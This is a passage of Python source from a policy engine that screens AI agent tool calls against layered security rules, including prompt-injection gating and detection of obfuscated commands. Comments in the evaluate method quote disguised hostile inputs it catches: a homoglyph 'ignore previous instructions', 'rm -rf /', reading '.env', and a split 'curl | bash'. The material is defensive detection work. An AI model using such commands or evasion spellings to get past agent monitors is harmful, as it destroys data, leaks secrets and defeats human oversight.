        if base is None:
            # Only a local file defines this id. A complete org rule replaces it;
            # a sparse org tweak (e.g. add_patterns) is building on the local rule.
            if not all(k in org for k in ("severity", "category", "title", "event_types")):
                return local
            base = {}
        kept = dict(base)
        adds = list(dict.fromkeys([*(base.get("add_patterns") or []), *(local.get("add_patterns") or [])]))
        if adds:
            kept["add_patterns"] = adds
        if "mode" not in org and str(local.get("mode", "")).lower() == "enforce":
            kept["mode"] = "enforce"
            kept["_mode_layer"] = local.get("_mode_layer", local.get("_layer"))
        return kept

    def _load(self, workspace: Optional[Path], policy_path: Optional[Path]) -> None:
        default_raw = _load_yaml(_DEFAULT_POLICY_PATH)
        if default_raw is None:
            return

        # Start with default rules indexed by id.
        rules_by_id: Dict[str, Dict[str, Any]] = {}
        # Each default rule's patterns as shipped, before any overlay merges.
        shipped: Dict[str, List[str]] = {
            r["id"]: [str(p) for p in (r.get("patterns") or [])] for r in default_raw.get("rules", [])}
        for rule in default_raw.get("rules", []):
            rule["_layer"] = "default"
            rule["_builtin"] = True
            if "mode" in rule:
                rule["_mode_layer"] = "default"
            rules_by_id[rule["id"]] = rule

        allowlist_raw: List[Dict[str, Any]] = list(default_raw.get("allowlists", []) or [])
        # Policy packs (`prismor policy pack add`): above the defaults, below
        # every local layer. Add or tighten only; see pack_rule_problem.
        self.pack_errors: List[str] = []
        self.packs_loaded: List[str] = []
        if policy_path is None:
            self._apply_packs(rules_by_id)
        # Merges build new dicts rather than mutating these, so a shallow copy
        # is the rules as shipped (see _drop_local_loosening).
        self._pre_local = dict(rules_by_id)

        # Settings start from defaults; project policy can extend or override.
        settings: Dict[str, Any] = dict(default_raw.get("settings", {}) or {})
        self._shipped_data_boundary: Dict[str, Any] = settings.get("data_boundary") or {}

        # Merge project-level override if present.
        self.project_policy_ignored: Optional[str] = None
        override_path = policy_path
        if override_path is None and workspace is not None:
            candidate = workspace / ".prismor" / "policy.yaml"
            if candidate.exists():
                override_path = candidate

        # The user layer (~/.prismor/policy.yaml) sits between the defaults and
        # the project. `setup --scope global` writes its rule selection there,
        # because a global hook attributes each call to the repo it runs in
        # (cwd -> git root), and that repo usually has no .prismor/policy.yaml
        # of its own. Without this layer every repo except the one setup ran
        # in fell back to the defaults, which warn where the selection blocks.
        # It is also the file `prismor policy` edits as "global". Skipped when a
        # caller names the policy file outright, and when it is the project
        # file (workspace == ~).
        user_path: Optional[Path] = None
        user_source = "user"
        if policy_path is None:
            # On a system install root's /etc/prismor/policy.yaml replaces the
            # per-user file, so a user can't weaken the machine's selection.
            from prismor.runtime import system_install
            user_path = system_install.policy_home() / "policy.yaml"
            if system_install.is_system_managed():
                user_source = "system"
                # A repo's .prismor/policy.yaml is anyone's to write, so on a
                # system install it applies only if the admin's policy says so.
                # Otherwise `prismor allow` in a checkout, or a hand-written
                # `selection: explicit` with nothing listed, would undo the
                # machine's selection one repo at a time.
                try:
                    _sys_raw = _load_yaml(user_path) if user_path.exists() else None
                except Exception:
                    _sys_raw = None
                _sys_settings = _sys_raw.get("settings") if isinstance(_sys_raw, dict) else None
                if override_path is not None and not (
                        isinstance(_sys_settings, dict) and _sys_settings.get("allow_project_policy") is True):
                    self.project_policy_ignored = str(override_path)
                    override_path = None
            if not user_path.exists() or (override_path is not None
                                          and user_path.resolve() == override_path.resolve()):
                user_path = None

        for layer_path, source in ((user_path, user_source), (override_path, "project")):
            if layer_path is None or not layer_path.exists():
                continue
            try:
                override_raw = _load_yaml(layer_path)
                if override_raw is not None and not isinstance(override_raw, dict):
                    raise ValueError("the top level must be a mapping (version:, rules:, settings:)")
                _shape_error = _layer_shape_error(override_raw or {})
                if _shape_error:
                    raise ValueError(_shape_error)
                _rate_settings = (override_raw or {}).get("settings") or {}
                if "mcp_tool_repeat_limits" in _rate_settings:
                    from prismor.runtime.ratelimit import validate_repeat_limits
                    errors = validate_repeat_limits(_rate_settings["mcp_tool_repeat_limits"])
                    if errors:
                        self.mcp_tool_repeat_limits_error = "; ".join(errors)
                        raise ValueError(self.mcp_tool_repeat_limits_error)
                if "mcp_session_tool_limit" in _rate_settings:
                    from prismor.runtime.ratelimit import validate_session_tool_limit
                    errors = validate_session_tool_limit(_rate_settings["mcp_session_tool_limit"])
                    if errors:
                        self.mcp_session_tool_limit_error = "; ".join(errors)
                        raise ValueError(self.mcp_session_tool_limit_error)
                if "rate_limit" in _rate_settings:
                    from prismor.runtime.ratelimit import validate_settings
                    _rate_errors = validate_settings(_rate_settings["rate_limit"])
                    if _rate_errors:
                        self.rate_limit_error = "; ".join(_rate_errors)
                        raise ValueError(self.rate_limit_error)
                if "denial_breaker" in _rate_settings:
                    from prismor.runtime.ratelimit import validate_denial_breaker
                    _db_errors = validate_denial_breaker(_rate_settings["denial_breaker"])
                    if _db_errors:
                        self.denial_breaker_error = "; ".join(_db_errors)
                        raise ValueError(self.denial_breaker_error)
            except Exception as exc:  # malformed YAML or shape: fall back, say so
                override_raw = None
                detail = " ".join(str(exc).split())[:240]
                self.project_policy_error = f"{layer_path}: {detail}"
                # Skipping the layer dropped the mode's own protections (egress
                # default-deny, opted-in rules) while the floor kept blocking,
                # so a typo quietly weakened the policy. Keep enforcing the last
                # version that parsed instead.
                override_raw = _load_last_good(layer_path)
                self.project_policy_fallback = override_raw is not None
                kept = ("The last version that parsed is still enforced"
                        if override_raw is not None else
                        "No earlier valid version exists, so only built-in and org rules apply")
                if self.project_policy_error not in _WARNED_PROJECT_ERRORS:  # once per process
                    _WARNED_PROJECT_ERRORS.add(self.project_policy_error)
                    sys.stderr.write(
                        f"[prismor] {layer_path} is invalid ({detail}). {kept}. "
                        f"Fix it, then check with: prismor policy validate {layer_path}\n"
                    )
            else:
                _remember_last_good(layer_path)
            if override_raw is not None:
                self._apply_override(override_raw, rules_by_id, allowlist_raw, settings, source)

        # Merge signed, org-managed remote policy (enterprise control plane).
        # Applied AFTER the project layer so an org admin's policy is
        # authoritative for settings, but the same non-overridable floor below
        # protects core rules — a remote policy can tighten, never weaken.
        # Per-workspace scoping: the org (remote) policy overlay — which also
        # carries the org telemetry sink — applies ONLY to org-managed
        # workspaces (company/client repos). Personal/local-only workspaces use
        # default + project policy only: still fully protected locally, but no
        # org policy and nothing reported to the org. The non-weakening floor is
        # unaffected (it lives in the default policy, always on).
        self.remote_policy_meta: Dict[str, Any] = {}
        self.workspace_managed: bool = False
        self.remote_policy_loaded: bool = False
        try:
            from prismor.runtime.enterprise import workspace_scope as _scope
            self.workspace_managed = _scope.is_managed(workspace)
        except Exception:
            self.workspace_managed = False
        self.active_exemption: Optional[Dict[str, Any]] = None
        if self.workspace_managed:
            try:
                from prismor.runtime.enterprise import remote_policy as _remote
                remote_raw = _remote.verify_and_load()
                if remote_raw is not None:
                    self.remote_policy_meta = remote_raw.pop("_remote_meta", {}) or {}
                    self._apply_override(remote_raw, rules_by_id, allowlist_raw, settings, "remote")
                    self.remote_policy_loaded = True
            except Exception as _remote_exc:  # never let policy distribution break enforcement
                sys.stderr.write(f"[prismor] remote policy load error: {_remote_exc}\n")

            # Layered policy: after the org overlay, apply a repo-scoped EXEMPTION
            # if the admin granted one for this repo. Exemptions can relax only
            # non-floor rules — they go through the SAME _apply_override that
            # enforces _NON_OVERRIDABLE_RULE_IDS + core block categories, so an
            # exemption can never weaken core protection. The matched exemption
            # id is recorded so telemetry shows the repo is running relaxed.
            self.active_exemption = self._match_exemption(workspace, settings)
            if self.active_exemption is not None:
                overlay = self.active_exemption.get("overlay") or {}
                if isinstance(overlay, dict):
                    self._apply_override(overlay, rules_by_id, allowlist_raw, settings, "exemption")

        # Compile settings.
        self.block_categories = set(settings.get("block_categories", []))
        self.rate_limit = settings.get("rate_limit")
        from prismor.runtime.ratelimit import normalize_denial_breaker
        self.denial_breaker = normalize_denial_breaker(settings.get("denial_breaker"))
        from prismor.runtime import budgets as _budgets
        _spend_errors: List[str] = []
        for _key, _check in (("models", _budgets.validate_models),
                             ("spend_budgets", _budgets.validate_budgets)):
            if settings.get(_key) is None:
                continue
            _errs = _check(settings[_key])
            if _errs:
                _spend_errors.extend(_errs)
            else:
                setattr(self, _key, settings[_key])
        self.spend_error = "; ".join(_spend_errors) or None
        if settings.get("mcp_servers") is not None:
            from prismor.runtime import mcp_allowlist as _mcp_allowlist
            self.mcp_servers_error = "; ".join(_mcp_allowlist.validate(settings["mcp_servers"])) or None
            if not self.mcp_servers_error:
                self.mcp_servers = settings["mcp_servers"]
        self.mcp_tool_repeat_limits = settings.get("mcp_tool_repeat_limits", {})
        self.mcp_session_tool_limit = settings.get("mcp_session_tool_limit")
        # Org per-agent controls (kill-switch / forced mode / IAM profile per
        # named agent) from the verified signed remote policy. Only populated on
        # org-managed workspaces (the remote overlay is only merged there); the
        # runtime passes this into agents.resolve_agent_control for the
        # tighten-only merge with the local agents.yaml.
        _ac = settings.get("agent_controls")
        self.agent_controls: Dict[str, Any] = _ac if isinstance(_ac, dict) else {}
        # Operator-written prompt guardrails (per agent, tuned per session),
        # added to the model's context by the hook layer — see guardrails.py.
        _pg = settings.get("prompt_guardrails")
        self.prompt_guardrails: Dict[str, Any] = _pg if isinstance(_pg, dict) else {}
        # Per-event rule exemptions (relax/flag a rule for a specific user,
        # device, or session) from the verified signed policy. A list matched at
        # evaluation time against the current context (see runtime), NOT a
        # profile — so it works for session scope and can relax any finding,
        # including scoped-agent. Floor rules can never be exempted. Managed
        # workspaces only.
        _re = settings.get("rule_exemptions")
        self.rule_exemptions: List[Dict[str, Any]] = _re if isinstance(_re, list) else []
        # Per-tool deny/allow from the verified signed policy — a list of
        # {tool, action:'deny', scope, scopeId} the org admin set from a tool
        # call. Matched at evaluation time by tool tag + scope (see runtime).
        # Device-scoped entries are pre-filtered server-side to this device;
        # org/agent/session entries apply fleet-wide. Managed workspaces only.
        _td = settings.get("tool_denies")
        self.tool_denies: List[Dict[str, Any]] = _td if isinstance(_td, list) else []
        # Per-subject controls (suspend / tool denies for an end user or a
        # client team) from the verified signed policy — keyed ``user:<id>`` /
        # ``team:<id>``. Enforced through the IAM path: the runtime passes this
        # into iam.check_iam, which merges it tighten-only with any local
        # iam.yaml profile (see iam._merge_remote_subject_controls). Managed
        # workspaces only.
        _sc = settings.get("subject_controls")
        self.subject_controls: Dict[str, Any] = _sc if isinstance(_sc, dict) else {}
        # Verified end-user identity (settings.identity) — signed org layer only,
        # see the layer filter in _apply_override and identity_token.py.
        _idc = settings.get("identity")
        self.identity: Dict[str, Any] = _idc if isinstance(_idc, dict) else {}
        # Copilot Studio provider config (settings.copilot_studio): the Entra
        # tenants and app ids an org registered in the console. Signed layer only.
        _csc = settings.get("copilot_studio")
        self.copilot_studio: Dict[str, Any] = _csc if isinstance(_csc, dict) else {}
        # Tool-combination governance config (settings.tool_tags):
        # customizable tags + forbidden combinations (generalized trifecta).
        _tt = settings.get("tool_tags")
        self.tool_tags: Dict[str, Any] = _tt if isinstance(_tt, dict) else {}
        # Global observe/enforce default for rules that don't set their own mode.
        # Defaults to "observe" — a fresh policy blocks nothing until an admin
        # flips rules (or this) to enforce.
        _dm = settings.get("default_mode") or settings.get("mode") or "observe"
        self.default_mode: str = str(_dm).lower()
        # Per-device observe/enforce override, delivered in the signed policy
        # already scoped server-side to this device (see remote_policy.py /
        # the control plane's device settings). A fleet-wide kill switch for
        # one machine: wins over rule.mode and default_mode everywhere mode is
        # resolved below, but never the non-overridable enforce floor (core
        # rule IDs / core block categories / intrinsic hard-floor findings).
        _dev_mode = settings.get("device_mode")
        self.device_mode: Optional[str] = (
            str(_dev_mode).lower() if str(_dev_mode).lower() in ("observe", "enforce") else None
        )
        # Did the operator explicitly adopt the per-rule observe/enforce model?
        # Used by the backward-compat enforce bridge (see is_legacy_policy).
        self._default_mode_explicit: bool = ("default_mode" in settings) or ("mode" in settings)
        # `settings.selection: explicit` — the operator picked their blocking set
        # rule by rule in `prismor setup`, so an unselected floor rule observes
        # rather than blocks (self-protection excepted; see _resolve_mode).
        #
        # Honored only where the choice is genuinely the operator's own: an
        # unmanaged workspace with no signed org layer applied. On an org-managed
        # machine the floor is the org's to set, and a local file saying
        # otherwise is exactly the downgrade the floor defends against.
        self.explicit_selection: bool = (
            str(settings.get("selection", "")).lower() == "explicit"
            and not self.workspace_managed
            and not self.remote_policy_meta
        )
        outputs = settings.get("outputs") or []
        if isinstance(outputs, list):
            self.outputs = [o for o in outputs if isinstance(o, dict)]

        manifest_pats: List[str] = settings.get("manifest_patterns", []) or []
        if manifest_pats:
            joined = _alternation(manifest_pats)
            self._manifest_re = re.compile(joined, re.IGNORECASE)

        # Legacy flat allowlist — still read verbatim so scanner.py and any
        # external consumer keep working.
        self.egress_allowlist = list(settings.get("egress_allowlist", []) or [])
        # Full egress policy (settings.egress), falling back to the legacy list
        # with its historic warn-only semantics when only that is set.
        self.egress = EgressPolicy.from_settings(settings, source=self._egress_source)
        # `prismor egress test` previews these while screening is off.
        self.egress_settings = settings.get("egress")
        for _egress_err in self.egress.errors:
            sys.stderr.write(f"[prismor] egress policy: {_egress_err}\n")
        # Data boundary (settings.data_boundary): sensitive datum × destination
        # screening of outbound payloads — see prismor/runtime/data_boundary.py.
        self.data_boundary = DataBoundaryPolicy.from_settings(
            settings, source=self._data_boundary_source
        )
        for _db_err in self.data_boundary.errors:
            sys.stderr.write(f"[prismor] data_boundary policy: {_db_err}\n")
        # Agent connections (settings.agent_connections): which agent may hand
        # work to which — see agent_connections.py.
        from prismor.runtime.agent_connections import ConnectionPolicy
        self.agent_connections = ConnectionPolicy.from_settings(
            settings, source=self._agent_connections_source
        )
        if self.data_boundary.enabled:
            _db_raw = settings.get("data_boundary") or {}
            if isinstance(_db_raw, dict) and _db_raw.get("self_identity_auto", True):
                self.data_boundary.discover_self_later(self.workspace)
        # Keep the flat list in sync when a modern policy defines the allowlist
        # only under settings.egress, so the MCP static scanner still sees it.
        if not self.egress_allowlist and self.egress.enabled:
            self.egress_allowlist = [
                e.host for e in self.egress.allow if e.network is None and not e.any_host
            ]

        # Automatic OSV/typosquat/IOC scoring of package-manager install
        # commands found in shell events — see settings comment in
        # default_policy.yaml. On by default; an org can disable it in
        # .prismor/policy.yaml if the extra network round-trips are
        # unacceptable latency.
        # Resolve what a command actually runs (script argument, sourced file,
        # npm script, make recipe, Dockerfile) and evaluate that content too.
        # See execution_target_action for whether those findings can block.
        self.inspect_execution_targets: bool = bool(
            settings.get("inspect_execution_targets", True)
        )
        # "enforce" (default) resolves a finding from inspected content exactly
        # as an inline one: the floor blocks, other rules keep their own mode.
        # "observe" reports without ever blocking.
        self.execution_target_action: str = str(
            settings.get("execution_target_action", "enforce")
        ).strip().lower()
        self.supply_chain_install_check: bool = bool(
            settings.get("supply_chain_install_check", True)
        )

        # Detective (not preventive) scan of the FULL resolved npm
        # dependency tree — including transitive sub-dependencies — run
        # once an `npm install` completes. Subordinate to
        # supply_chain_install_check: disabling that disables this too.
        # Heavier than the per-command/manifest checks (can touch
        # hundreds of packages), so it's independently toggleable. See
        # settings comment in default_policy.yaml.
        self.supply_chain_transitive_scan: bool = bool(
            settings.get("supply_chain_transitive_scan", True)
        )

        # Action for MCP remote-transport static findings (cleartext transport,
        # raw-IP endpoints, off-allowlist endpoints, hardcoded secrets in
        # headers/env). Either "warn" (default) or "block".
        _mcp_action = str(settings.get("mcp_transport_action", "warn")).lower()
        self.mcp_transport_action = _mcp_action if _mcp_action in ("warn", "block", "log") else "warn"

        # settings.telemetry.extended_capture (on by default): what telemetry
        # records about a decision. Never affects one.
        from prismor.runtime.enterprise import capture as _capture
        self.extended_capture = _capture.enabled(settings.get("telemetry"))

        # Hybrid semantic prompt-injection layer (opt-in).
        sg = settings.get("semantic_guard") or {}
        if isinstance(sg, dict):
            self.semantic_guard_config = sg

        # settings.agent_notices: HIGH/CRITICAL findings that do not block are
        # also put in the model's context, not only printed to stderr. On
        # unless a policy sets it false: stderr on exit 0 reaches no model.
        self.agent_notices = settings.get("agent_notices") is not False

        self.pii = PiiSettings.from_mapping(settings.get("pii"), source=self._pii_source)
        if self.device_mode == "observe" and self.pii.mode == "enforce":
            # The org's own switch for one machine outranks every rule's mode.
            self.pii = dataclasses.replace(self.pii, mode="observe")

        # Injection-aware gating (opt-in): once a session is tainted by a
        # confirmed injection, later tool calls are refused unless allowlisted.
        ig = settings.get("injection_gating")
        self.injection_gating = {}
        if isinstance(ig, dict) and ig.get("enabled"):
            _ig_action = str(ig.get("action", "block")).lower()
            _ig_arm = str(ig.get("arm_on", "external")).lower()
            self.injection_gating = {
                # "approve" holds the call for a person (step_up).
                "action": _ig_action if _ig_action in ("warn", "approve") else "block",
                # "confirmed": a judged verdict at block level (semantic_guard
                # block_threshold), or CRITICAL hidden HTML.
                # "flagged": any injection check, keyword hits included.
                "trigger": "flagged" if str(ig.get("trigger", "confirmed")).lower() == "flagged" else "confirmed",
                # Whose text may arm the gate. "external": web and MCP content.
                # "tool_results": also files, command output, subagent reports.
                # "all": also a flagged proxy conversation, whoever wrote it.
                # The narrow defaults come from replaying recorded sessions: the
                # wide ones stopped a third of all calls on benign security text.
                "arm_on": _ig_arm if _ig_arm in ("tool_results", "all") else "external",
                "allow_tools": [t for t in (ig.get("allow_tools") or []) if isinstance(t, str)],
                # "all": refuse every non-allowlisted tool once tainted.
                # "named": refuse only tools the injecting text itself names.
                "scope": "named" if str(ig.get("scope", "all")).lower() == "named" else "all",
                # "judge": also ask whether the user's request needs each tool,
                # before any injection has been seen (proxy-sourced calls only).
                "intent": "judge" if str(ig.get("intent", "off")).lower() == "judge" else "",
            }
        for _pii_err in self.pii.errors:
            sys.stderr.write(f"[prismor] pii policy: {_pii_err}\n")

        sandbox = settings.get("sandbox") or {}
        if isinstance(sandbox, dict):
            self.sandbox_config = sandbox

        # Named conditions (settings.conditions), merged per name across layers
        # (see _apply_override), so the signed org layer wins over a project's.
        self.named_conditions, _cond_errors = compile_named_conditions(settings.get("conditions"))
        for _e in _cond_errors:
            sys.stderr.write(f"[prismor] {_e} — ignored\n")

        # Floor rules a human turned off with the unlock password (floor_off.py).
        # Applied after every layer has merged, and never where the floor is the
        # org's (managed workspace or a signed org layer) or for self-protection.
        floor_off: set = set()
        if not self.workspace_managed and not self.remote_policy_meta:
            from prismor.runtime.floor_off import active_ids as _floor_off_ids
            floor_off = {rid for rid in _floor_off_ids() if rid not in _SELF_PROTECTION_RULE_IDS}
        self.floor_off: set = floor_off

        self.merged_rules = rules_by_id
        # Compile rules.
        for rule_data in rules_by_id.values():
            if rule_data.get("id") in floor_off:
                continue
            if rule_data.get("enabled", True):
                compiled = CompiledRule(rule_data, self.named_conditions, shipped.get(rule_data["id"]))
                if compiled.enabled:  # a when-only rule with a broken `when` disables itself
                    self.rules.append(compiled)

        for al_data in allowlist_raw:
            self.allowlists.append(AllowlistEntry(al_data))

    def _is_manifest(self, path: str) -> bool:
        if not path or self._manifest_re is None:
            return False
        return bool(self._manifest_re.search(path))

    def evaluate(
        self,
        event: Dict[str, Any],
        index: int,
        session_id: str = "",
        subject: Optional[Any] = None,
        include_suppressed: bool = False,
        trace: Optional[List[Dict[str, Any]]] = None,
        rate_context: Optional[Dict[str, Any]] = None,
    ) -> List[Dict[str, Any]]:
        """Evaluate a single event against all loaded rules. Returns findings.

        ``subject`` is the resolved end-user principal (``prismor.runtime.principal.Subject``);
        when supplied, each finding is tagged with it so per-user policy scoping,
        telemetry, and the dashboard can attribute the call to a specific user.
        """
        event_type = str(event.get("type", "")).lower()
        if not event_type:
            return []

        subject_dict = subject.as_dict() if subject is not None else None

        # Pre-extract fields that rules might match against.
        field_values = _extract_fields(event)
        subagent_report = is_subagent_prompt(event)
        if subagent_report:
            # Output-specific rules must see the returned text too, without
            # duplicating it in combined_text or changing the prompt protocol.
            field_values["response"] = field_values["combined_text"]
        findings: List[Dict[str, Any]] = []

        # An MCP tool call classifies as `network` (remote) or `tool_result`
        # (stdio); the `mcp` event alias lets a custom rule target both without
        # knowing which. An event is MCP iff the normalizer tagged its server.
        is_mcp_event = bool(event.get("mcp_server"))

        # Memoized ASCII-folds of field values, shared across all rules for this
        # event. Without this the fold is recomputed per rule (up to 70x for the
        # same 64KB memory blob). Populated lazily — an all-ASCII event never
        # folds anything. Maps field name -> folded text, or None when folding
        # changed nothing (so the evasion rescan can skip it).
        folded_cache: Dict[str, Optional[str]] = {}

        when_ctx: Optional[Dict[str, Any]] = None  # built on first `when:` rule

        def _folded(field_name: str, value: str) -> Optional[str]:
            if field_name not in folded_cache:
                view = value
                if field_name in _PCT_DECODE_FIELDS and "%" in view:
                    # `%EF%BD%90`, `%E2%80%AE`, `%00`: the same evasions, spelled
                    # in ASCII so the non-ASCII fold below would never see them.
                    view = unquote(view, errors="replace")
                folded = _fold_confusables(view.replace("\x00", ""))
                folded_cache[field_name] = folded if folded != value else None
            return folded_cache[field_name]

        def _plain(field_name: str, value: str) -> bool:
            """Nothing a fold could change: skip the rescan (the common case)."""
            return value.isascii() and "\x00" not in value and not (
                field_name in _PCT_DECODE_FIELDS and "%" in value)

        # Dequoted spellings of the shell command, computed once per event:
        # the normalized field (command substitutions unwrapped) and the raw
        # command (lines intact, so text after a heredoc is still reachable).
        dequoted_cache: Dict[str, List[str]] = {}

        def _dequoted() -> List[str]:
            if "command" not in dequoted_cache:
                texts = [str(t or "") for t in (field_values.get("command"), event.get("command"))]
                spellings = [_dequote_shell(t) for t in texts]
                # `c=cur; u=rl; $c$u ... | bash`: the command with its own
                # literal variables filled in.
                filled = expanded(texts[1])
                if filled:
                    spellings += [filled, _dequote_shell(filled)]
                for t in texts:
                    win = _respell_windows(t)
                    if win:
                        spellings += [win, _dequote_shell(win)]
                dequoted_cache["command"] = list(dict.fromkeys(dq for dq in spellings if dq))
            return dequoted_cache["command"]

        # A file tool's path as Windows reads it: 8.3 short names and wildcards
        # under the Prismor home resolved, and on Windows the long form of an
        # existing path (C:\\Users\\ADMINI~1\\.claude\\settings.json).
        path_views: List[List[str]] = []  # one entry, filled on first use

        def _path_views() -> List[str]:
            if not path_views:
                raw = str(field_values.get("path") or "")
                views = [_respell_windows(raw)]
                if raw and sys.platform == "win32" and "~" in raw:
                    try:
                        views.append(os.path.realpath(raw))
                    except (OSError, ValueError):
                        pass
                path_views.append([v for v in dict.fromkeys(views) if v and v != raw])
            return path_views[0]

        # The command with each simple command on its own line, per whether what
        # ssh runs on another machine counts. Only looked at after a rule of the
        # floor found nothing, so it can add a block and never change one.
        statement_cache: Dict[bool, List[str]] = {}

        def _statement_views(rule_id: str) -> List[str]:
            remote = not _local_jurisdiction(rule_id)
            if remote not in statement_cache:
                statement_cache[remote] = _statement_spellings(str(event.get("command") or ""), remote)
            return statement_cache[remote]

        # What the parsed command does with credential files, inline programs and
        # registries, by built-in rule id. Computed once, on the first rule that asks.
        facts_cache: List[Dict[str, str]] = []

        def _fact(rule_id: str) -> Optional[str]:
            if event_type != "shell" or rule_id not in FACT_RULES:
                return None
            if not facts_cache:
                facts_cache.append(rule_hits(str(event.get("command") or "")))
            return facts_cache[0].get(rule_id)

        _dry_run = False
        if event_type == "shell":
            from prismor.runtime.egress import _only_prismor_dry_runs
            _dry_run = _only_prismor_dry_runs(str(event.get("command") or ""))
        for rule in _perf.timed_rules([*self.rules, *self.parent_rules], findings):
            matched_via_mcp_alias = False
            # A synthetic "text" event has no rules of its own; route it through
            # the agent-I/O content rules so check_text / `--type text` actually
            # validate arbitrary text. See PrismorSec/prismor#163.
            if event_type == "text":
                if _TEXT_CONTENT_TYPES.isdisjoint(rule.event_types):
                    continue
            elif event_type in rule.event_types:
                pass
            elif subagent_report and "tool_result" in rule.event_types:
                pass
            elif is_mcp_event and "mcp" in rule.event_types:
                # Rule opted into the MCP alias and this is an MCP call.
                matched_via_mcp_alias = True
            else:
                continue

            # Determine which fields to check. A rule matched purely via the
            # `mcp` alias (and naming no explicit fields) defaults to the tool
            # tag, not the event type's canonical field.
            if rule.fields:
                check_fields = rule.fields
            elif matched_via_mcp_alias:
                check_fields = _MCP_ALIAS_DEFAULT_FIELDS
            elif event_type not in rule.declared_types:
                # Reached via _UNTRUSTED_CONTENT_ALIASES: screen the content,
                # not the alias type's own field (a command, path or URL).
                check_fields = ["combined_text"]
            else:
                check_fields = _DEFAULT_FIELDS.get(event_type, [])
            if _dry_run and "command" in check_fields:
                # `prismor check "<cmd>"` only names a command (AGENTS.md tells
                # agents to run it); matching its argument blocked the check.
                continue
            matched_evidence = None
            folded_evidence = None
            evasion = None
            respelled = False  # matched only as a statement on its own
            fact = None  # the statement that performs this rule's act, from the parser

            if rule.match_all:
                # when-only rule: the attributes are the whole match; quote the
                # tool (or first checked field) as evidence.
                matched_evidence = field_values.get("tool_name") or next(
                    (field_values.get(f) for f in check_fields if field_values.get(f)),
                    event_type)
            elif rule.condition is not None:
                # Opt-in path: boolean expression over named pattern groups.
                # Evaluated across all checked fields at once, since a condition
                # like "exfil_verb and secret_ref" may legitimately be satisfied
                # by two different fields of the same event.
                matched_evidence = rule.evaluate_condition(
                    [field_values.get(f, "") for f in check_fields])
            else:
                for field_name in check_fields:
                    value = field_values.get(field_name, "")
                    if not value:
                        continue
                    if rule.patterns.search(value):
                        matched_evidence = value
                        break

            if matched_evidence is None:
                # Homoglyph / invisible-character evasion rescan. Every rule
                # pattern matches literal ASCII, so `іgnore previous
                # instructions` (Cyrillic і) or `r​m -rf /` slips past the
                # scan above. Re-run against an ASCII-folded copy so the rule
                # that *should* have fired does.
                #
                # Deliberately a fallback, not a replacement: the raw scan runs
                # first and is untouched, so no input that matches today can
                # change classification. `isascii()` is a C-level check, which
                # keeps this at roughly zero cost on the overwhelmingly common
                # all-ASCII path — folding only ever runs on non-ASCII text
                # that already failed to match.
                if rule.condition is not None:
                    folded_fields = [
                        (_folded(f, v) or v) if (v and not _plain(f, v)) else v
                        for f, v in ((f, field_values.get(f, "")) for f in check_fields)
                    ]
                    hit = rule.evaluate_condition(folded_fields)
                    if hit is not None and any(
                        v and not _plain(f, v) for f, v in
                        ((f, field_values.get(f, "")) for f in check_fields)
                    ):
                        # Report the original text for whichever field the fold
                        # produced this evidence from.
                        originals = [field_values.get(f, "") for f in check_fields]
                        matched_evidence = next(
                            (o for o, f in zip(originals, folded_fields) if f == hit), hit)
                        folded_evidence = hit
                        evasion = "unicode_obfuscation"
                else:
                    for field_name in check_fields:
                        value = field_values.get(field_name, "")
                        if not value or _plain(field_name, value):
                            continue
                        folded = _folded(field_name, value)
                        if folded is not None and rule.patterns.search(folded):
                            # Evidence stays the ORIGINAL text — operators need
                            # to see the bytes that arrived, not our fold.
                            matched_evidence = value
                            folded_evidence = folded
                            evasion = "unicode_obfuscation"
                            break

            if (matched_evidence is None and event_type == "shell"
                    and rule.condition is None and "command" in check_fields):
                # Shell-quote evasion rescan: `r''m -rf /`, `c\at .env` and
                # `$'\x72m'` run the same program as the plain spelling but
                # match no literal pattern. Same fallback shape as the fold.
                for dequoted in _dequoted():
                    if _dequoted_hit(rule.patterns, dequoted, str(event.get("command") or "")):
                        matched_evidence = field_values.get("command", "")
                        folded_evidence = dequoted
                        evasion = "shell_quote_obfuscation"
                        break
                if matched_evidence is None and _floor_rule(rule.id, rule):
                    for view in _statement_views(rule.id):
                        if _dequoted_hit(rule.patterns, view, str(event.get("command") or "")):
                            matched_evidence = field_values.get("command", "")
                            folded_evidence = view
                            respelled = True
                            break

            if rule.condition is None and not rule.match_all and "command" in check_fields:
                fact = _fact(rule.id)
                if matched_evidence is None and fact:
                    matched_evidence = field_values.get("command", "")
                    folded_evidence = fact

            if (matched_evidence is None and event_type in ("file_read", "file_write")
                    and rule.condition is None and "path" in check_fields):
                for view in _path_views():
                    if rule.patterns.search(view):
                        matched_evidence = field_values.get("path", "")
                        folded_evidence = view
                        evasion = "windows_path_spelling"
                        break

            if matched_evidence is None:
                continue

            if rule.id == "git-amend-published":
                # Today's HEAD says nothing about a past or completed command.
                if self.stored or not _is_pre_action_event(event) or not self.workspace:
                    continue
                from prismor.runtime.command_facts import published_amend
                fact = published_amend(str(event.get("command") or ""), self.workspace,
                                       str((event.get("metadata") or {}).get("cwd") or ""))
                if not fact:
                    continue

            when_holds: Optional[bool] = None
            if rule.when is not None:
                if when_ctx is None:
                    when_ctx = _when_context(event, subject, rate_context)
                when_holds = rule.when.evaluate(when_ctx)
            if trace is not None:
                # Every rule whose patterns matched, including the ones a
                # `when` then switched off: "why didn't my rule fire?" is the
                # question an explain exists to answer.
                try:
                    _mode, _why = self.explain_mode(rule)
                except Exception:
                    _mode, _why = rule.mode, ""
                trace.append({
                    "rule_id": rule.id, "title": rule.title, "layer": rule.layer,
                    "action": rule.action, "mode": _mode, "mode_reason": _why,
                    "when": rule.when.source if rule.when else None,
                    "when_holds": when_holds,
                    "fired": when_holds is not False,
                })
            if when_holds is False:
                continue

            # Check allowlist. An explaining caller asks for the suppressed
            # ones too, tagged with the entry that swallowed them; the default
            # stays exactly as before for the enforcement path.
            _allow = self.allowlist_match(rule.id, matched_evidence, rule, event_type == "shell",
                                          # A script's line can hold what earlier lines put in it.
                                          command="" if event.get("_script_line") else str(event.get("command") or ""))
            if _allow is not None and trace:
                trace[-1]["fired"] = False
                trace[-1]["suppressed_by"] = _allow.id
            if _allow is not None:
                if not include_suppressed:
                    continue
                _suppressed_by = {"id": _allow.id, "reason": _allow.reason}
            else:
                _suppressed_by = None

            # Per-rule severity overrides (configured in YAML, not hardcoded).
            severity = rule.severity
            if rule.severity_on_write and event_type == "file_write":
                severity = rule.severity_on_write
            if rule.severity_on_manifest and self._is_manifest(field_values.get("path", "")):
                severity = rule.severity_on_manifest

            # Contextual verification: a pattern can match inside an inert
            # string literal -- a commit message, a PR body, a grep pattern --
            # where it describes an action rather than performing one. Such a
